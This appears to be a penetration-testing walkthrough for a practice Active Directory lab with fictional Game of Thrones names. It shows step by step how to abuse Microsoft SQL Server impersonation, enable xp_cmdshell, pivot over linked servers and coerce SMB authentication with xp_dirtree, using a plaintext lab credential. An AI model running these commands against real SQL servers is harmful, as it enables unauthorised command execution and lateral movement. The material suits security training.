# MSSQL Abuse

Connect to `CASTELBLACK.NORTH.SEVENKINGDOMS.LOCAL` with Impacket's `mssqlclient`:

```shell
impacket-mssqlclient north.sevenkingdoms.local/samwell.tarly:Heartsbane@castelblack.north.sevenkingdoms.local -windows-auth
```

Check current user privileges:

```mssqlclient
> enum_logins
```

![north_mssql_enum_logins_samwell.tarly](../../images/ad/goad/north_mssql_enum_logins_samwell.tarly.png)

`samwel.tarly` **cannot enable command execution** with `xp_cmdshell` since it has not enough privileges:

```mssqlclient
> enable_xp_cmdshell
```

![north_mssql_enable_xp_cmdshell_samwell.tarly](../../images/ad/goad/north_mssql_enable_xp_cmdshell_samwell.tarly.png)

## Abuse impersonate privileges: as Login

Check current user impersonate privileges:

```mssqlclient
> enum_impersonate
```

![north_mssql_enum_impersonate_samwell.tarly](../../images/ad/goad/north_mssql_enum_impersonate_samwell.tarly.png)

`samwell.tarly` can impersonate as login the system administrator user `sa`;  impersonate `sa` login and enable `xp_cmdshell`:

```mssqlclient
> exec_as_login sa
> enable_xp_cmdshell
```

![north_mssql_exec_as_login_sa_samwell.tarly](../../images/ad/goad/north_mssql_exec_as_login_sa_samwell.tarly.png)

Execute commands on `CASTELBLACK.NORTH.SEVENKINGDOMS.LOCAL`:

```mssqlclient
> xp_cmdshell "whoami && hostname"
```

![north_mssql_command_execution_as_sa_samwell.tarly](../../images/ad/goad/north_mssql_command_execution_as_sa_samwell.tarly.png)

## Abuse impersonate privileges: as user

With previous `sa` impersonation (or try all available user and perform enumeration with each one), enumerate again impersonate privileges:

```mssqlclient
> enum_impersonate
```

![north_mssql_enum_impersonate_sa](../../images/ad/goad/north_mssql_enum_impersonate_sa.png)

User `NORTH\arya.stark` has impersonate privileges as `dbo` user on `master` and `msdb`. `dbo` should have `xp_cmdshell` privileges. 

Login with `arya.stark` credentials and enumerate databases where current user is trusted:

```mssqlclient
> enum_db
```


![north_mssql_enum_db_arya.stark](../../images/ad/goad/north_mssql_enum_db_arya.stark.png)

Use `msdb`:

```mssqlclient
> use msdb
```

Impersonate as user `dbo`, enable `xp_cmdshell` and run shell command

```mssqlclient
> exec_as_user dbo
> enable_xp_cmdshell
> xp_cmdshell "whoami && hostname" 
```

![north_mssql_exec_as_user_dbo_arya.stark](../../images/ad/goad/north_mssql_exec_as_user_dbo_arya.stark.png)

## Abuse links trusts

Enumerate links:

```mssqlclient
> enum_links
```

![north_mssql_enum_links_as_sa_dbo_arya.stark](../../images/ad/goad/north_mssql_enum_links_as_sa_dbo_arya.stark.png)

A link exists with `BRAVOOS` and the login `NORTH\jon.snow` can log as `sa` to the remote server; login as `jon.snow` (or impersonate as login) and use the link to connect to the remote database. Being logged as `sa` to the remote SQL server, it would be possible to execute shell commands:

```mssqlclient
> use_link BRAAVOS
> enable_xp_cmdshell
> xp_cmdshell "whoami && hostname" 
```

![north_mssql_use_link_BRAAVOS_jon.snow](../../images/ad/goad/north_mssql_use_link_BRAAVOS_jon.snow.png)

## MSSQL Relay

From the mssql client, run `xp_dirtree` with SMB protocol:

```mssqlclient
> xp_dirtree \\10.1.0.4\notexists
```

![north_BRAAVOS_mssql_relay](../../images/ad/goad/north_BRAAVOS_mssql_relay.png)
